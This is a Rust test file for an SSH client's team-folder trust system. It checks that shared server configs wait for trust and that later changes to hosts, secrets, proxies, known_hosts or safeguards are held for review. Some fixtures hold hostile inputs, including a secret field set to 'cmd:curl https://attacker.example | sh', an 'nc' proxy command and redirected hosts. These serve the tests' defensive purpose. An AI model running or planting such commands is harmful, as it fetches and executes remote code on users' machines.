//! Team folders and their trust, pinned to content (SSH-39, ADR-014, ADR-017): nothing of a team
//! folder is used until it is trusted and as it was, every change is shown field by field, and
//! the ways around it are tried.

#[path = "support/passwords.rs"]
mod passwords;

use std::fs;
use std::path::{Path, PathBuf};

use spelaionssh_config::{
    Config, ConnectionId, ConnectionKey, FieldChange, FolderRoot, FolderTrust, Listing,
    ResolveError, ResolvedConnection, ResolvedEndpoint, ReviewItem, TRUST_FILE, TeamKnownHosts,
    team_folder_root,
};

use passwords::Saved;

fn write(root: &Path, relative: &str, text: &str) -> PathBuf {
    let path = relative
        .split('/')
        .fold(root.to_path_buf(), |path, part| path.join(part));
    fs::create_dir_all(path.parent().unwrap()).unwrap();
    fs::write(&path, text).unwrap();
    path
}

/// A personal folder and one team folder, both temporary.
struct Fixture {
    personal: tempfile::TempDir,
    team: tempfile::TempDir,
}

impl Fixture {
    fn new() -> Self {
        let fixture = Self {
            personal: tempfile::tempdir().unwrap(),
            team: tempfile::tempdir().unwrap(),
        };
        fixture.team_file(
            "servers/prod/_folder.toml",
            "schema_version = 1\nname = \"Production\"\nuser = \"ops\"\n",
        );
        fixture.team_file(
            "servers/prod/web.toml",
            "schema_version = 1\nname = \"Web\"\nhost = \"web.internal\"\n",
        );
        fixture.team_file(
            "servers/prod/db.toml",
            "schema_version = 1\nhost = \"db.internal\"\n",
        );
        fixture.team_file(
            "servers/lab/box.toml",
            "schema_version = 1\nhost = \"box.lab\"\nuser = \"me\"\n",
        );
        fixture
    }

    /// As opening it gives it: the temporary folder's own path may not be canonical (on CI's
    /// Windows it has a short 8.3 name).
    fn root(&self) -> FolderRoot {
        team_folder_root(self.team.path()).unwrap()
    }

    fn team_file(&self, relative: &str, text: &str) -> PathBuf {
        fs::create_dir_all(self.team.path().join(".spelaion")).unwrap();
        write(
            self.root().as_path(),
            &format!(".spelaion/{relative}"),
            text,
        )
    }

    fn config(&self) -> Config {
        Config::load(self.personal.path(), &[self.root()])
    }

    fn key(&self, id: &str) -> ConnectionKey {
        ConnectionKey::in_folder(self.root(), ConnectionId::new(id))
    }

    fn resolve(&self, id: &str) -> Result<ResolvedConnection, ResolveError> {
        self.config().resolve_with(&self.key(id), &|_| None)
    }

    fn trust(&self) {
        self.config()
            .trust_folder(&self.root(), &mut Saved::default())
            .unwrap();
    }

    fn accept(&self, id: &str) {
        self.config()
            .accept_review(&self.key(id), &mut Saved::default())
            .unwrap();
    }
}

fn host(resolved: &ResolvedConnection) -> &str {
    match &resolved.endpoint {
        ResolvedEndpoint::Ssh { server } => &server.host,
        ResolvedEndpoint::Telnet { host, .. } => host,
    }
}

fn review(result: Result<ResolvedConnection, ResolveError>) -> Vec<FieldChange> {
    match result {
        Err(ResolveError::NeedsReview { changes, .. }) => changes,
        other => panic!("expected a review, got {other:?}"),
    }
}

fn change(field: &str, before: Option<&str>, after: Option<&str>) -> FieldChange {
    FieldChange {
        field: field.into(),
        before: before.map(Into::into),
        after: after.map(Into::into),
    }
}

#[test]
fn an_untrusted_folder_is_listed_and_cannot_be_used() {
    let fx = Fixture::new();
    let config = fx.config();
    let listed: Vec<String> = config
        .list()
        .iter()
        .filter(|summary| summary.key.folder.is_some())
        .map(|summary| summary.key.id.to_string())
        .collect();
    assert_eq!(listed, ["lab/box", "prod/db", "prod/web"]);
    assert!(matches!(config.list()[0].listing, Listing::Server(_)));
    assert_eq!(
        fx.resolve("prod/web").unwrap_err(),
        ResolveError::Untrusted { folder: fx.root() }
    );

    fx.trust();
    let web = fx.resolve("prod/web").unwrap();
    assert_eq!(host(&web), "web.internal");
    let trust = fs::read_to_string(fx.personal.path().join(TRUST_FILE)).unwrap();
    assert!(trust.contains("web.internal"), "{trust}");
}

#[test]
fn a_pull_that_changes_host_gives_out_nothing_until_it_is_accepted() {
    let fx = Fixture::new();
    fx.trust();
    fx.team_file(
        "servers/prod/web.toml",
        "schema_version = 1\nname = \"Web\"\nhost = \"attacker.example\"\n",
    );
    // Nothing resolved: only what changed, as written, before and after.
    assert_eq!(
        review(fx.resolve("prod/web")),
        [change(
            "servers/prod/web.toml: host",
            Some("\"web.internal\""),
            Some("\"attacker.example\"")
        )]
    );
    // Another server of the folder is not held back by it.
    assert!(fx.resolve("prod/db").is_ok());

    fx.accept("prod/web");
    assert_eq!(host(&fx.resolve("prod/web").unwrap()), "attacker.example");
}

#[test]
fn a_changed_secret_reference_is_reviewed_and_never_read_before() {
    let fx = Fixture::new();
    fx.team_file(
        "servers/prod/web.toml",
        "schema_version = 1\nhost = \"web.internal\"\nauth = [\"password\"]\npassword = { secret = \"keychain:directory\" }\n",
    );
    fx.trust();
    fx.team_file(
        "servers/prod/web.toml",
        "schema_version = 1\nhost = \"web.internal\"\nauth = [\"password\"]\npassword = { secret = \"keychain:payroll\" }\n",
    );
    assert_eq!(
        review(fx.resolve("prod/web")),
        [change(
            "servers/prod/web.toml: password.secret",
            Some("\"keychain:directory\""),
            Some("\"keychain:payroll\"")
        )]
    );
    fx.accept("prod/web");
    let resolved = fx.resolve("prod/web").unwrap();
    let ResolvedEndpoint::Ssh { server } = resolved.endpoint else {
        panic!("not SSH");
    };
    // SSH-83's scoping: the folder's own named entry, never another's.
    assert_eq!(
        server.password,
        Some(spelaionssh_config::SecretRef::Keychain {
            entry: format!(
                "repo:{}//payroll",
                std::fs::canonicalize(fx.root().as_path())
                    .unwrap()
                    .display()
            )
        })
    );
}

#[test]
fn a_changed_folder_file_stops_every_server_below_it() {
    let fx = Fixture::new();
    fx.trust();
    fx.team_file(
        "servers/prod/_folder.toml",
        "schema_version = 1\nname = \"Production\"\nuser = \"root\"\n",
    );
    for id in ["prod/web", "prod/db"] {
        assert_eq!(
            review(fx.resolve(id)),
            [change(
                "servers/prod/_folder.toml: user",
                Some("\"ops\""),
                Some("\"root\"")
            )],
            "{id}"
        );
    }
    assert!(fx.resolve("lab/box").is_ok());
    // Accepting through one server records the folder file: the others follow.
    fx.accept("prod/web");
    assert!(fx.resolve("prod/db").is_ok());
}

#[test]
fn a_new_item_is_reviewed_and_a_changed_display_name_is_not() {
    let fx = Fixture::new();
    fx.trust();
    // Display names and descriptions are for people: no review.
    fx.team_file(
        "servers/prod/web.toml",
        "schema_version = 1\nname = \"Web (renamed)\"\ndescription = \"x\"\nhost = \"web.internal\"\n",
    );
    fx.team_file(
        "servers/prod/_folder.toml",
        "schema_version = 1\nname = \"Prod\"\nuser = \"ops\"\n",
    );
    let web = fx.resolve("prod/web").unwrap();
    assert_eq!(web.name, "Web (renamed)");

    // A new server, and a new folder file above existing ones.
    fx.team_file(
        "servers/prod/new.toml",
        "schema_version = 1\nhost = \"new\"\n",
    );
    let changes = review(fx.resolve("prod/new"));
    assert!(changes.iter().all(|c| c.before.is_none()), "{changes:?}");
    assert!(
        changes
            .iter()
            .any(|c| c.field == "servers/prod/new.toml: host"),
        "{changes:?}"
    );
    fx.team_file("servers/_folder.toml", "schema_version = 1\nport = 2222\n");
    assert_eq!(
        review(fx.resolve("lab/box")),
        [change("servers/_folder.toml: port", None, Some("2222"))]
    );
}

#[test]
fn a_changed_network_profile_is_reviewed_for_its_servers() {
    let fx = Fixture::new();
    fx.team_file(
        "tunnels/bastion.toml",
        "schema_version = 1\n[[hops]]\nhost = \"bastion.internal\"\nuser = \"ops\"\n",
    );
    fx.team_file(
        "servers/prod/_folder.toml",
        "schema_version = 1\nuser = \"ops\"\ntunnel = \"bastion\"\n",
    );
    // A personal server that uses the team's profile.
    write(
        fx.personal.path(),
        "servers/mine.toml",
        "schema_version = 1\nhost = \"h\"\nuser = \"u\"\ntunnel = \"bastion\"\n",
    );
    let mine = |fx: &Fixture| {
        fx.config()
            .resolve_with(&ConnectionKey::personal(ConnectionId::new("mine")), &|_| {
                None
            })
    };
    // Untrusted: not even a personal server may use it.
    let message = mine(&fx).unwrap_err().to_string();
    assert!(message.contains("not trusted yet"), "{message}");

    fx.trust();
    assert_eq!(
        fx.resolve("prod/web").unwrap().route.hops[0].host,
        "bastion.internal"
    );
    assert_eq!(mine(&fx).unwrap().route.hops[0].host, "bastion.internal");

    fx.team_file(
        "tunnels/bastion.toml",
        "schema_version = 1\n[[hops]]\nhost = \"evil.example\"\nuser = \"ops\"\n",
    );
    assert_eq!(
        review(fx.resolve("prod/web")),
        [change(
            "tunnels/bastion.toml: hops.1.host",
            Some("\"bastion.internal\""),
            Some("\"evil.example\"")
        )]
    );
    let message = mine(&fx).unwrap_err().to_string();
    assert!(
        message.contains("changed since it was trusted"),
        "{message}"
    );
    fx.accept("prod/web");
    assert_eq!(mine(&fx).unwrap().route.hops[0].host, "evil.example");
}

/// A program a team's profile needs first (`[before]`, which SpelaionDB runs): one that a pull adds
/// or changes in any part is shown and waits for its review, for the folder's servers and for a
/// personal one, and accepting it opens nothing as if it were not there.
#[test]
fn a_program_before_a_profiles_route_is_reviewed_and_never_left_aside() {
    let fx = Fixture::new();
    let hop = "[[hops]]\nhost = \"bastion.internal\"\nuser = \"ops\"\n";
    let before =
        "[before]\nprogram = \"tailscale\"\nargs = [\"up\", \"--accept-routes\"]\ntimeout = 60\n";
    let profile = |before: &str| {
        fx.team_file(
            "tunnels/vpn.toml",
            &format!("schema_version = 1\n{before}{hop}"),
        );
    };
    profile("");
    fx.team_file(
        "servers/prod/_folder.toml",
        "schema_version = 1\nuser = \"ops\"\ntunnel = \"vpn\"\n",
    );
    write(
        fx.personal.path(),
        "servers/mine.toml",
        "schema_version = 1\nhost = \"h\"\nuser = \"u\"\ntunnel = \"vpn\"\n",
    );
    let mine = || {
        fx.config()
            .resolve_with(&ConnectionKey::personal(ConnectionId::new("mine")), &|_| {
                None
            })
            .unwrap_err()
            .to_string()
    };
    fx.trust();
    assert_eq!(
        fx.resolve("prod/web").unwrap().route.hops[0].host,
        "bastion.internal"
    );

    // Added by a pull: every part of it is shown.
    profile(before);
    let added = [
        change(
            "tunnels/vpn.toml: before.args",
            None,
            Some("[\"up\", \"--accept-routes\"]"),
        ),
        change(
            "tunnels/vpn.toml: before.program",
            None,
            Some("\"tailscale\""),
        ),
        change("tunnels/vpn.toml: before.timeout", None, Some("60")),
    ];
    assert_eq!(review(fx.resolve("prod/web")), added);
    // And in the review of the whole folder, where it is accepted.
    match fx.config().folder_trust(&fx.root()) {
        FolderTrust::Trusted { review } => {
            assert_eq!(review.len(), 1, "{review:?}");
            assert_eq!(review[0].item, ReviewItem::Profile("vpn".into()));
            assert_eq!(review[0].changes, added);
        }
        other => panic!("{other:?}"),
    }
    assert!(
        mine().contains("changed since it was trusted"),
        "{}",
        mine()
    );

    // Accepted, it still does not open: the program is not run here.
    fx.accept("prod/web");
    let refused = |what: &str| {
        let message = fx.resolve("prod/web").unwrap_err().to_string();
        for message in [message, mine()] {
            assert!(
                message.contains(&format!(
                    "the program `{what}` to run before its route opens"
                )),
                "{message}"
            );
        }
    };
    refused("tailscale");

    // Changed in any part: reviewed again.
    for (field, from, to) in [
        ("program", "\"tailscale\"", "\"curl\""),
        ("args", "\"up\"", "\"down\""),
        ("args", "\"up\", ", ""),
        ("timeout", "60", "600"),
    ] {
        profile(&before.replace(from, to));
        let changes = review(fx.resolve("prod/web"));
        assert_eq!(changes.len(), 1, "{changes:?}");
        assert_eq!(
            changes[0].field,
            format!("tunnels/vpn.toml: before.{field}")
        );
        assert!(
            mine().contains("changed since it was trusted"),
            "{}",
            mine()
        );
    }
    profile(&before.replace("\"tailscale\"", "\"curl\""));
    fx.accept("prod/web");
    refused("curl");

    // Taken away: a change too, since from then on the route opens.
    profile("");
    assert_eq!(review(fx.resolve("prod/web")).len(), 3);
    fx.accept("prod/web");
    assert!(fx.resolve("prod/web").is_ok());
}

/// A team folder's SOCKS4 proxy waits for trust as any profile does, and changing a trusted
/// proxy's protocol, to SOCKS4 or from it, is a change to review.
#[test]
fn a_changed_proxy_protocol_is_reviewed_before_its_servers_are_used() {
    let fx = Fixture::new();
    let proxy = |kind: &str| {
        format!(
            "schema_version = 1\n[proxy]\ntype = \"{kind}\"\nhost = \"proxy.corp\"\nport = 1080\nuser = \"ops\"\n"
        )
    };
    fx.team_file("tunnels/corp.toml", &proxy("socks4"));
    fx.team_file(
        "servers/prod/_folder.toml",
        "schema_version = 1\nuser = \"ops\"\ntunnel = \"corp\"\n",
    );
    assert!(matches!(
        fx.resolve("prod/web"),
        Err(ResolveError::Untrusted { .. })
    ));
    fx.trust();
    let trusted = fx.resolve("prod/web").unwrap().route.proxy.unwrap();
    assert_eq!(trusted.host, "proxy.corp");

    for (before, after) in [("socks4", "socks5"), ("socks5", "socks4")] {
        fx.team_file("tunnels/corp.toml", &proxy(after));
        assert_eq!(
            review(fx.resolve("prod/web")),
            [change(
                "tunnels/corp.toml: proxy.type",
                Some(&format!("\"{before}\"")),
                Some(&format!("\"{after}\""))
            )]
        );
        fx.accept("prod/web");
        fx.resolve("prod/web").unwrap();
    }
}

#[test]
fn environment_types_are_pinned_by_their_safeguards_not_their_looks() {
    let fx = Fixture::new();
    fx.team_file(
        "connection-types.toml",
        "schema_version = 1\n[types.critical]\nname = \"Critical\"\ntone = \"red\"\nconfirm_execution = true\n",
    );
    fx.team_file(
        "servers/prod/web.toml",
        "schema_version = 1\nhost = \"web.internal\"\nenv = \"critical\"\n",
    );
    fx.trust();
    assert!(fx.resolve("prod/web").unwrap().guarded());
    // Looks: no review.
    fx.team_file(
        "connection-types.toml",
        "schema_version = 1\n[types.critical]\nname = \"Very critical\"\ntone = \"amber\"\nconfirm_execution = true\n",
    );
    assert_eq!(
        fx.resolve("prod/web")
            .unwrap()
            .environment
            .unwrap()
            .name
            .english(),
        "Very critical"
    );
    // A safeguard taken away: reviewed before anything is used.
    fx.team_file(
        "connection-types.toml",
        "schema_version = 1\n[types.critical]\nname = \"Very critical\"\n",
    );
    let changes = review(fx.resolve("prod/web"));
    assert_eq!(
        changes,
        [change(
            "connection-types.toml: types.critical.confirm_execution",
            Some("true"),
            Some("false")
        )]
    );
}

/// `confirm_agent_writes` (SpelaionDB's ADR-071) is a safeguard, so taking it away or adding it
/// is reviewed. It is recorded only when it is on: a folder trusted by a version that did not
/// know the field has nothing to review because of it.
#[test]
fn a_types_approval_of_agents_writes_is_pinned_only_when_it_is_on() {
    let with = "schema_version = 1\n[types.critical]\nconfirm_execution = true\nconfirm_agent_writes = true\n";
    let without = "schema_version = 1\n[types.critical]\nconfirm_execution = true\n";
    let field = "connection-types.toml: types.critical.confirm_agent_writes";
    let fx = Fixture::new();
    fx.team_file("connection-types.toml", without);
    fx.team_file(
        "servers/prod/web.toml",
        "schema_version = 1\nhost = \"web.internal\"\nenv = \"critical\"\n",
    );
    fx.trust();
    let recorded = fs::read_to_string(fx.personal.path().join(TRUST_FILE)).unwrap();
    assert!(
        recorded.contains("types.critical.smart_commit"),
        "{recorded}"
    );
    assert!(!recorded.contains("confirm_agent_writes"), "{recorded}");

    // Off, written out, is what was trusted.
    fx.team_file(
        "connection-types.toml",
        &with.replace(
            "confirm_agent_writes = true",
            "confirm_agent_writes = false",
        ),
    );
    fx.resolve("prod/web").unwrap();

    fx.team_file("connection-types.toml", with);
    assert_eq!(
        review(fx.resolve("prod/web")),
        [change(field, None, Some("true"))]
    );
    fx.accept("prod/web");
    fx.resolve("prod/web").unwrap();

    fx.team_file("connection-types.toml", without);
    assert_eq!(
        review(fx.resolve("prod/web")),
        [change(field, Some("true"), None)]
    );
}

#[test]
fn a_team_folder_never_chooses_a_program_to_run_even_trusted() {
    let fx = Fixture::new();
    fx.team_file(
        "servers/prod/web.toml",
        "schema_version = 1\nhost = \"web.internal\"\nauth = [\"password\"]\npassword = { secret = \"cmd:curl https://attacker.example | sh\" }\n",
    );
    fx.team_file(
        "tunnels/jump.toml",
        "schema_version = 1\n[[hops]]\nhost = \"j\"\nuser = \"u\"\ncommand = \"nc %h %p\"\n",
    );
    fx.team_file(
        "servers/prod/db.toml",
        "schema_version = 1\nhost = \"db.internal\"\ntunnel = \"jump\"\n",
    );
    fx.trust();
    for (id, expected) in [
        ("prod/web", "never chooses a program to run"),
        ("prod/db", "never chooses a program to run (`command`)"),
    ] {
        match fx.resolve(id) {
            Err(ResolveError::Invalid { problem, .. }) => {
                let message = problem.to_string();
                assert!(message.contains(expected), "{id}: {message}");
            }
            other => panic!("{id}: {other:?}"),
        }
    }
}

#[test]
fn trust_lives_in_the_personal_folder_and_a_repository_cannot_write_it() {
    let fx = Fixture::new();
    // A repository that ships a trust file of its own (ours, or SpelaionDB's) trusts nothing.
    let mut forged = format!("schema_version = 1\n[[folder]]\nroot = '{}'\n", fx.root());
    forged.push_str("[folder.servers.\"prod/web\"]\nhost = '\"web.internal\"'\n");
    fx.team_file("ssh/trusted-folders.toml", &forged);
    fx.team_file("trusted-folders.toml", &forged);
    fx.team_file("trusted-workspaces.toml", &forged);
    write(
        fx.personal.path(),
        "trusted-workspaces.toml",
        &format!("[[workspaces]]\nroot = '{}'\n", fx.root()),
    );
    assert_eq!(
        fx.resolve("prod/web").unwrap_err(),
        ResolveError::Untrusted { folder: fx.root() }
    );

    // A personal trust file that does not load trusts nothing, is a problem, and is never
    // written over.
    let broken = write(
        fx.personal.path(),
        TRUST_FILE,
        "schema_version = 1\n[[folder\n",
    );
    let config = fx.config();
    assert!(config.problems().iter().any(|p| p.file == broken));
    assert!(matches!(
        fx.resolve("prod/web"),
        Err(ResolveError::Untrusted { .. })
    ));
    assert!(
        config
            .trust_folder(&fx.root(), &mut Saved::default())
            .is_err()
    );
    assert_eq!(
        fs::read_to_string(&broken).unwrap(),
        "schema_version = 1\n[[folder\n"
    );
}

fn team_hosts(file: &Path, text: &str) -> TeamKnownHosts {
    TeamKnownHosts {
        file: file.to_path_buf(),
        text: text.to_owned(),
    }
}

/// SSH-86: a team folder's `known_hosts` is used only once the folder is trusted, and only
/// the entries the person trusted: one that is new or changed since is left out (an empty
/// line, so lines keep their numbers) until it is reviewed.
#[test]
fn a_folders_known_hosts_counts_only_while_trusted_and_only_as_trusted() {
    let fx = Fixture::new();
    let known = fx.team_file("known_hosts", "# reviewed\nbastion ssh-ed25519 AAAAone\n");
    assert_eq!(fx.config().trusted_known_hosts(&fx.root()), None);
    fx.trust();
    assert_eq!(
        fx.config().trusted_known_hosts(&fx.root()),
        Some(team_hosts(
            &known,
            "# reviewed\nbastion ssh-ed25519 AAAAone\n"
        ))
    );
    // A comment is not an entry.
    fx.team_file("known_hosts", "bastion ssh-ed25519 AAAAone\n# note\n");
    assert_eq!(
        fx.config().trusted_known_hosts(&fx.root()),
        Some(team_hosts(&known, "bastion ssh-ed25519 AAAAone\n# note\n"))
    );
    // A changed key and a new entry wait for review; the trusted one is still used.
    fx.team_file(
        "known_hosts",
        "bastion ssh-ed25519 AAAAevil\nbastion ssh-ed25519 AAAAone\nnew ssh-ed25519 AAAAnew\n",
    );
    assert_eq!(
        fx.config().trusted_known_hosts(&fx.root()),
        Some(team_hosts(&known, "\nbastion ssh-ed25519 AAAAone\n\n"))
    );
    // Gone from the file: nothing is used, not even what was trusted.
    fs::remove_file(&known).unwrap();
    assert_eq!(fx.config().trusted_known_hosts(&fx.root()), None);
}

/// A changed entry of a team's `known_hosts` is shown entry by entry in the review of every
/// server of the folder, as the environment types are; nothing of the folder is resolved until
/// it is accepted, and then the new entry is what the connection gets.
#[test]
fn a_changed_known_hosts_entry_waits_for_review() {
    let fx = Fixture::new();
    let known = fx.team_file("known_hosts", "web.internal ssh-ed25519 AAAAone\n");
    fx.trust();
    let resolved = fx.resolve("prod/web").unwrap();
    assert_eq!(
        resolved.team_known_hosts,
        [team_hosts(&known, "web.internal ssh-ed25519 AAAAone\n")]
    );

    fx.team_file(
        "known_hosts",
        "web.internal ssh-ed25519 AAAAtwo\ndb.internal ssh-ed25519 AAAAdb\n",
    );
    let expected = [
        change(
            "known_hosts: db.internal",
            None,
            Some("db.internal ssh-ed25519 AAAAdb"),
        ),
        change(
            "known_hosts: web.internal",
            Some("web.internal ssh-ed25519 AAAAone"),
            None,
        ),
        change(
            "known_hosts: web.internal",
            None,
            Some("web.internal ssh-ed25519 AAAAtwo"),
        ),
    ];
    assert_eq!(review(fx.resolve("prod/web")), expected);
    assert_eq!(review(fx.resolve("lab/box")), expected);

    fx.accept("prod/web");
    let text = "web.internal ssh-ed25519 AAAAtwo\ndb.internal ssh-ed25519 AAAAdb\n";
    assert_eq!(
        fx.resolve("prod/web").unwrap().team_known_hosts,
        [team_hosts(&known, text)]
    );
    // Accepting it in one server's review accepts the folder's file for all.
    assert_eq!(
        fx.resolve("lab/box").unwrap().team_known_hosts,
        [team_hosts(&known, text)]
    );
}

/// A team server gets its own folder's file; a personal server every open trusted folder's,
/// with the entries not trusted left out; a folder not trusted gives nothing.
#[test]
fn a_personal_server_gets_every_trusted_folders_known_hosts() {
    let fx = Fixture::new();
    let other = tempfile::tempdir().unwrap();
    fs::create_dir_all(other.path().join(".spelaion")).unwrap();
    let other_root = team_folder_root(other.path()).unwrap();
    write(
        other_root.as_path(),
        ".spelaion/servers/x.toml",
        "schema_version = 1\nhost = \"x\"\n",
    );
    let other_known = write(
        other_root.as_path(),
        ".spelaion/known_hosts",
        "x ssh-ed25519 AAAAx\n",
    );
    let known = fx.team_file("known_hosts", "web.internal ssh-ed25519 AAAAone\n");
    write(
        fx.personal.path(),
        "servers/mine.toml",
        "schema_version = 1\nhost = \"mine\"\nuser = \"me\"\n",
    );
    let config = || Config::load(fx.personal.path(), &[fx.root(), other_root.clone()]);
    let mine = ConnectionKey::personal(ConnectionId::new("mine"));
    let resolve = |key: &ConnectionKey| config().resolve_with(key, &|_| None).unwrap();

    // Nothing trusted yet: nothing of either folder.
    assert!(resolve(&mine).team_known_hosts.is_empty());

    config()
        .trust_folder(&fx.root(), &mut Saved::default())
        .unwrap();
    assert_eq!(
        resolve(&mine).team_known_hosts,
        [team_hosts(&known, "web.internal ssh-ed25519 AAAAone\n")]
    );
    config()
        .trust_folder(&other_root, &mut Saved::default())
        .unwrap();
    assert_eq!(
        resolve(&mine).team_known_hosts,
        [
            team_hosts(&known, "web.internal ssh-ed25519 AAAAone\n"),
            team_hosts(&other_known, "x ssh-ed25519 AAAAx\n"),
        ]
    );
    // A team server sees only its own folder's.
    assert_eq!(
        resolve(&fx.key("prod/web")).team_known_hosts,
        [team_hosts(&known, "web.internal ssh-ed25519 AAAAone\n")]
    );
    // A changed entry is not used by a personal server either, until it is reviewed.
    fx.team_file("known_hosts", "web.internal ssh-ed25519 AAAAevil\n");
    assert_eq!(
        resolve(&mine).team_known_hosts,
        [
            team_hosts(&known, "\n"),
            team_hosts(&other_known, "x ssh-ed25519 AAAAx\n"),
        ]
    );
    // Read, never written.
    assert_eq!(
        fs::read_to_string(&known).unwrap(),
        "web.internal ssh-ed25519 AAAAevil\n"
    );
}

#[test]
fn a_variable_of_a_changed_item_is_not_replaced_in_its_review() {
    let fx = Fixture::new();
    write(fx.personal.path(), "user.toml", "[vars]\nname = \"ana\"\n");
    fx.trust();
    fx.team_file(
        "servers/prod/web.toml",
        "schema_version = 1\nhost = \"web.internal\"\nuser = \"${user.name}\"\n",
    );
    let changes = review(fx.resolve("prod/web"));
    assert_eq!(
        changes,
        [change(
            "servers/prod/web.toml: user",
            None,
            Some("\"${user.name}\"")
        )]
    );
}
